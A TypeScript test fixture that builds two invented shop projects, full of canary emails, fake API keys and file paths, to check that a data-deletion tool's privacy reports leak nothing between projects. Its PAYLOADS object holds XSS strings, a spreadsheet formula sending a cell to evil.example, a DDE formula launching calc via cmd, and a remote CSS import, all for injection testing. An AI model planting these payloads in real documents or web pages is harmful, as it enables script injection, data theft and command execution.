/**
 * Two invented projects for the privacy tests of the report. Every position that can carry free text
 * or an identifier into `buildReports` holds a canary of its own project: if a canary shows up where
 * it must not, the test names the position. Nothing here is real data; the strings only look like it.
 */
import {
  addCaseEvent,
  openCase,
  viewCase,
  type DsarCase,
  type RightStepId,
  type ReviewResult,
} from '@stonekeep/core';
import { przelewy24Capabilities } from '../src/capabilities/przelewy24.js';
import { stripeCapabilities } from '../src/capabilities/stripe.js';
import {
  assessRequest,
  type AssessableReport,
  type ManualConfirmation,
  type RetentionApproval,
} from '../src/coverage.js';
import type { ReportInput } from '../src/report/build.js';

export const TODAY = '2026-12-10';
const STARTED_AT = '2026-12-02T08:00:00.000Z';
const CONFIRMED_ON = '2026-12-04';

export type Key = 'wisla' | 'odra';

/** Strings that must never appear in the output of another project. */
export interface ProjectFixture {
  key: Key;
  client: string;
  project: string;
  caseNumber: string;
  runId: string;
  commit: string;
  /** Own names the report may print: the business, the project, the case number. */
  names: string[];
  /** Names the owner gave to the data. Printed on purpose. */
  labels: string[];
  /** Values and secrets: in no output of any project, not even the appendix. */
  secrets: string[];
  /** Identifiers: allowed in the appendix of the same project, never in the client report. */
  internal: string[];
  tables: string[];
  /** Hashes of the map and the policy, and the commit. */
  hashes: string[];
  /** A manual confirmation that is fine on its face. Evidence is a plain case reference. */
  confirmation: ManualConfirmation;
  /** The deletion report of 0.9.0 for the same connectors: no id, no coverage. */
  oldReport: AssessableReport;
  /** Real run, the manual step of Przelewy24 not confirmed yet. */
  input: (over?: Partial<ReportInput>) => ReportInput;
  /** The same run, the case closed, the manual step confirmed with a plain reference. */
  closedInput: (over?: Partial<ReportInput>) => ReportInput;
  oldInput: (over?: Partial<ReportInput>) => ReportInput;
  report: (tweak?: (r: Record<string, unknown>) => void) => AssessableReport;
  approvals: RetentionApproval[];
  dsar: (state: 'open' | 'closed') => DsarCase;
}

const cap = (key: Key): string => (key === 'wisla' ? 'Wisła' : 'Odra');
const LONG = 'Zażółć gęślą jaźń, pchnąć w tę łódź jeża lub ośm skrzyń fig. '.repeat(120);

/** Payloads for the places that are rendered. Used by the hostile variants. */
export const PAYLOADS = {
  script: (t: string) => `<script>alert('${t}')</script>`,
  img: (t: string) => `<img src=x onerror=alert('${t}')>`,
  svg: (t: string) => `"><svg onload=alert('${t}')>`,
  js: () => 'javascript:alert(1)',
  attr: (t: string) => `" onmouseover="alert('${t}')" x="`,
  formula: (t: string) => `=HYPERLINK("https://evil.example/${t}?x="&A1;"klik")`,
  formula2: () => `@SUM(1+1)*cmd|' /C calc'!A0`,
  link: (t: string) => `<a href="https://evil.example/${t}">kliknij</a>`,
  style: () => `<style>@import url(https://evil.example/x.css)</style>`,
  bidi: () => 'Sklep \u202eEKROW\u202c \u200bkanarek',
};

export function fixture(key: Key): ProjectFixture {
  const t = key;
  const C = cap(key);
  const client = `Sklep ${C}`;
  const caseNumber = `${key.toUpperCase()}-2026-0${key === 'wisla' ? 14 : 7}`;
  const runId =
    key === 'wisla'
      ? '3f1c9e2a-6b4d-4e8a-9c21-5d7a0b8e1f34'
      : '9a7e5c13-2d80-4b6f-a1e9-0c4b7d6f2e58';
  const commit = (key === 'wisla' ? 'c0ffee5' : 'badc0de').padEnd(40, key === 'wisla' ? '1' : '2');
  const mapSha = (key === 'wisla' ? 'ab' : 'cd').repeat(32);
  const policySha = (key === 'wisla' ? '12' : '34').repeat(32);

  const tables = [`klienci_${t}`, `zamowienia_${t}`, `faktury_${t}`, `logi_${t}`];
  const email = `anna.${t}.kanarek@example.test`;
  const subjectKey = `subj-${t}-kanarek-99`;
  const stripeId = `cus_${t}k8f2a9c1`;
  const apiKey = `sk_live_51${t[0]?.toUpperCase()}${t.slice(1)}KANAREKabcdefghijklmnop`;
  const whsec = `whsec_${t}KANAREKxyz123`;
  const absWin = `C:\\Users\\${t}\\sprawa\\dowod-kanarek.pdf`;
  const absPosix = `/home/${t}/kanarek/dowod.pdf`;
  const author = `Jan Kanarek-${t} <jan.kanarek.${t}@example.test>`;
  const note = `Notatka łącznika ${t}-KANAREK-NOTATKA: klient pisał o zwrocie`;
  const error = `Stripe 402 dla ${email}: klucz ${apiKey}, plik ${absPosix}`;
  const evidenceBad = `zgłoszenie od ${email}, skan ${absWin}`;
  const labelBad = `Faktury ${email}`;

  const secrets = [
    email,
    subjectKey,
    stripeId,
    apiKey,
    whsec,
    absWin,
    absPosix,
    author,
    note,
    error,
    evidenceBad,
    labelBad,
    `${t}-KANAREK-NOTATKA`,
    `dowod-kanarek`,
    `kanarek-${t}-powod`,
    `kanarek-${t}-dowod`,
    `Kanarek-${t}`,
    `kanarek.${t}`,
    `KANAREK`,
  ];
  const internal = [...tables, `${t}-ext`, runId];

  const confirmation: ManualConfirmation = {
    report: runId,
    connector: 'przelewy24',
    resource: 'transaction',
    confirmedBy: 'osoba prowadząca sprawę',
    confirmedOn: CONFIRMED_ON,
    evidence: `zgłoszenie ${key === 'wisla' ? '2026/14' : '2026/07'} do Przelewy24`,
  };

  const approvals: RetentionApproval[] = [
    {
      connector: 'postgres',
      resource: tables[2] as string,
      reference: 'ROPA: rejestr czynności 4',
      approvedBy: 'administrator danych',
      approvedOn: '2026-01-10',
      reviewBy: '2027-06-30',
    },
    {
      connector: 'postgres',
      resource: tables[3] as string,
      reference: 'ROPA: rejestr czynności 5',
      approvedBy: 'administrator danych',
      approvedOn: '2026-01-11',
      reviewBy: '2027-07-31',
    },
    {
      connector: 'stripe',
      resource: 'invoice',
      reference: 'ROPA: rejestr czynności 4',
      approvedBy: 'administrator danych',
      approvedOn: '2026-01-10',
      reviewBy: '2027-06-30',
    },
    {
      connector: 'stripe',
      resource: 'guest_payment',
      reference: 'Decyzja: sklep nie przyjmuje płatności gości',
      approvedBy: 'administrator danych',
      approvedOn: '2026-01-10',
      reviewBy: '2027-06-30',
    },
    // Named in every run that finds a customer: the program does not read this list.
    {
      connector: 'stripe',
      resource: 'legacy_source',
      reference: 'Decyzja: sklep nigdy nie zapisywał kart starszym sposobem',
      approvedBy: 'administrator danych',
      approvedOn: '2026-01-10',
      reviewBy: '2027-06-30',
    },
  ];

  const report = (tweak?: (r: Record<string, unknown>) => void): AssessableReport => {
    const r: Record<string, unknown> = {
      id: runId,
      operation: 'delete',
      mode: 'anonymize',
      dryRun: false,
      status: 'completed',
      startedAt: STARTED_AT,
      finishedAt: '2026-12-02T08:00:04.000Z',
      durationMs: 4000,
      // Extra members that a real report could carry and that must never be copied anywhere.
      subject: subjectKey,
      hints: [`Sprawdź ${email}`, note],
      connectors: [
        {
          connector: 'postgres',
          type: 'postgres',
          status: 'succeeded',
          durationMs: 120,
          note,
          database: {
            operation: 'delete',
            mode: 'anonymize',
            dryRun: false,
            totalRows: 6,
            subjectFound: true,
            skipped: [],
            uncovered: [{ table: tables[3], reason: 'excluded' }],
            steps: [
              { table: tables[0], action: 'anonymize', rows: 1, columns: ['email'], remaining: 0 },
              { table: tables[1], action: 'delete', rows: 3, columns: [], remaining: 0 },
              {
                table: tables[2],
                action: 'retain',
                rows: 2,
                columns: [],
                reason: `faktury ${email}`,
              },
            ],
          },
        },
        {
          connector: 'stripe',
          type: 'stripe',
          status: 'succeeded',
          durationMs: 800,
          note,
          steps: [{ action: 'delete', resource: 'customer', count: 1, id: stripeId }],
          coverage: [
            { resource: 'customer', state: 'executed', reason: 'acknowledged_by_system', count: 1 },
            {
              resource: 'payment_method',
              state: 'executed',
              reason: 'acknowledged_by_system',
              count: 2,
            },
            { resource: 'invoice', state: 'retained', reason: 'kept_by_rule', count: 4 },
            ...['tax_id', 'other_customer', 'subscription', 'payment'].map((resource) => ({
              resource,
              state: 'no_match',
              reason: 'not_found_by_exact_id',
              count: 0,
            })),
            ...['guest_payment', 'legacy_source'].map((resource) => ({
              resource,
              state: 'unknown',
              reason: 'not_covered',
              count: null,
              cause: 'out_of_reach',
            })),
          ],
        },
        {
          connector: 'przelewy24',
          type: 'przelewy24',
          status: 'succeeded',
          durationMs: 90,
          note,
          error: { message: error, code: 'x' },
          coverage: [
            {
              resource: 'transaction',
              state: 'manual_required',
              reason: 'no_erase_api',
              count: null,
            },
          ],
        },
      ],
      request: undefined,
    };
    tweak?.(r);
    // What the run itself would have saved. A report without it, or with another one, was changed.
    if ('request' in r && r['request'] === undefined) {
      const result = { ...r };
      delete result['request'];
      r['request'] = assessRequest(result as unknown as AssessableReport, { today: TODAY });
    }
    return r as unknown as AssessableReport;
  };

  /** The same run as 0.9.0 wrote it: no id, no coverage, no `subjectFound`, no `uncovered`. */
  const oldReport = report((r) => {
    delete r['id'];
    delete r['request'];
    for (const c of r['connectors'] as Record<string, unknown>[]) {
      delete c['coverage'];
      const db = c['database'] as Record<string, unknown> | undefined;
      if (db) {
        delete db['subjectFound'];
        delete db['uncovered'];
      }
    }
  });

  const review: ReviewResult = {
    version: 1,
    ok: true,
    findings: [
      {
        rule: 'field-added',
        fieldId: `${tables[0]}.telefon`,
        blocking: false,
        location: { file: absWin, line: 12 },
        after: email,
      },
      {
        rule: 'recipient-added',
        fieldId: `${tables[1]}.adres`,
        blocking: true,
        location: { file: absPosix, line: 3 },
        before: undefined,
        after: 'stripe',
      },
      {
        rule: 'field-removed',
        fieldId: `${tables[2]}.nip`,
        blocking: false,
        location: { file: `src/${t}-kanarek.ts`, line: 1 },
      },
    ],
  };

  const labelsFor = () => ({
    project,
    tables: {
      [tables[0] as string]: 'Konta klientów',
      [tables[1] as string]: 'Zamówienia',
      [tables[2] as string]: 'Faktury',
      [tables[3] as string]: 'Dzienniki systemowe',
    },
    systems: { postgres: `sklep ${C}` },
  });
  const project = `sklep-${t}`;
  const names = [client, project, caseNumber, C];
  const labels = [`sklep ${C}`];

  const context = {
    tool: { name: '@stonekeep/core', version: '0.9.0' },
    commit,
    dirty: false,
    dataMap: { version: 1, sha256: mapSha },
    policy: { version: 1, sha256: policySha },
    // Not part of the type: someone may add it later. It must not be copied anywhere.
    author,
  };

  const dsar = (state: 'open' | 'closed'): DsarCase => {
    let minute = 0;
    let day = '2026-12-01';
    const at = () => `${day}T10:${String(minute++).padStart(2, '0')}:00+01:00`;
    const entry = () => ({
      by: 'osoba upoważniona',
      reason: `kanarek-${t}-powod`,
      evidence: `kanarek-${t}-dowod`,
    });
    let c = openCase(caseNumber, {
      ...entry(),
      at: at(),
      receivedAt: '2026-12-01T09:12:00+01:00',
      rights: ['erasure'],
    });
    const settle = (step: RightStepId, more: object = {}) => {
      c = addCaseEvent(c, {
        type: 'step_settled',
        ...entry(),
        at: at(),
        step,
        outcome: 'done',
        ...more,
      });
    };
    const ready = (stop: RightStepId[]) => {
      for (;;) {
        const s = viewCase(c, '2026-12-01').steps.find(
          (x) => x.status === 'ready' && !stop.includes(x.id),
        );
        if (!s) return;
        settle(s.id);
      }
    };
    ready(['erase', 'answer_person', 'minimise_case_file', 'notify_recipients']);
    if (state === 'open') return c;
    // `erase` is settled only on the day of the run or later, with a closable assessment.
    const closable = assessRequest(report(), {
      approvals,
      today: TODAY,
      confirmations: [confirmation],
    });
    day = '2026-12-04';
    c = addCaseEvent(c, {
      type: 'step_settled',
      ...entry(),
      at: at(),
      step: 'erase',
      outcome: 'done',
      closure: { reportId: runId, decision: closable.decision, canConfirm: closable.canConfirm },
    });
    day = '2026-12-05';
    ready([]);
    return addCaseEvent(c, { type: 'closed', ...entry(), at: at() });
  };

  const base = (): ReportInput => ({
    client,
    project,
    caseNumber,
    today: TODAY,
    labels: labelsFor(),
    context,
    deletion: { project, caseNumber, report: report() },
    approvals,
    dsar: { project, case: dsar('open') },
    review: { project, result: review },
    capabilities: [
      { type: 'stripe', capabilities: stripeCapabilities },
      { type: 'przelewy24', capabilities: przelewy24Capabilities },
    ],
  });

  return {
    key,
    client,
    project,
    caseNumber,
    runId,
    commit,
    names,
    labels,
    secrets,
    internal,
    tables,
    hashes: [commit, commit.slice(0, 7), mapSha, policySha],
    confirmation,
    oldReport,
    approvals,
    report,
    dsar,
    input: (over = {}) => ({ ...base(), ...over }),
    closedInput: (over = {}) => ({
      ...base(),
      confirmations: [confirmation],
      dsar: { project, case: dsar('closed') },
      ...over,
    }),
    oldInput: (over = {}) => ({
      ...base(),
      deletion: { project, caseNumber, report: oldReport },
      approvals: [],
      ...over,
    }),
  };
}

export const WISLA = fixture('wisla');
export const ODRA = fixture('odra');

/** Everything that identifies a project, for the check that nothing of it reaches another one. */
export function allOf(p: ProjectFixture): string[] {
  return [
    ...p.names,
    ...p.secrets,
    ...p.internal,
    ...p.hashes,
    p.client,
    p.project,
    p.caseNumber,
    p.runId,
    ...p.labels,
  ].filter((s) => s.length >= 4);
}

/** The two report folders of one project as files: the page and the model of each. */
export function filesOf(
  html: { client: string; technical: string },
  models: { client: unknown; technical: unknown },
): { path: string; content: string }[] {
  return [
    { path: 'raport.html', content: html.client },
    { path: 'raport.json', content: `${JSON.stringify(models.client, null, 2)}\n` },
    { path: 'zalacznik-techniczny.html', content: html.technical },
    {
      path: 'zalacznik-techniczny.json',
      content: `${JSON.stringify(models.technical, null, 2)}\n`,
    },
  ];
}

export { LONG };
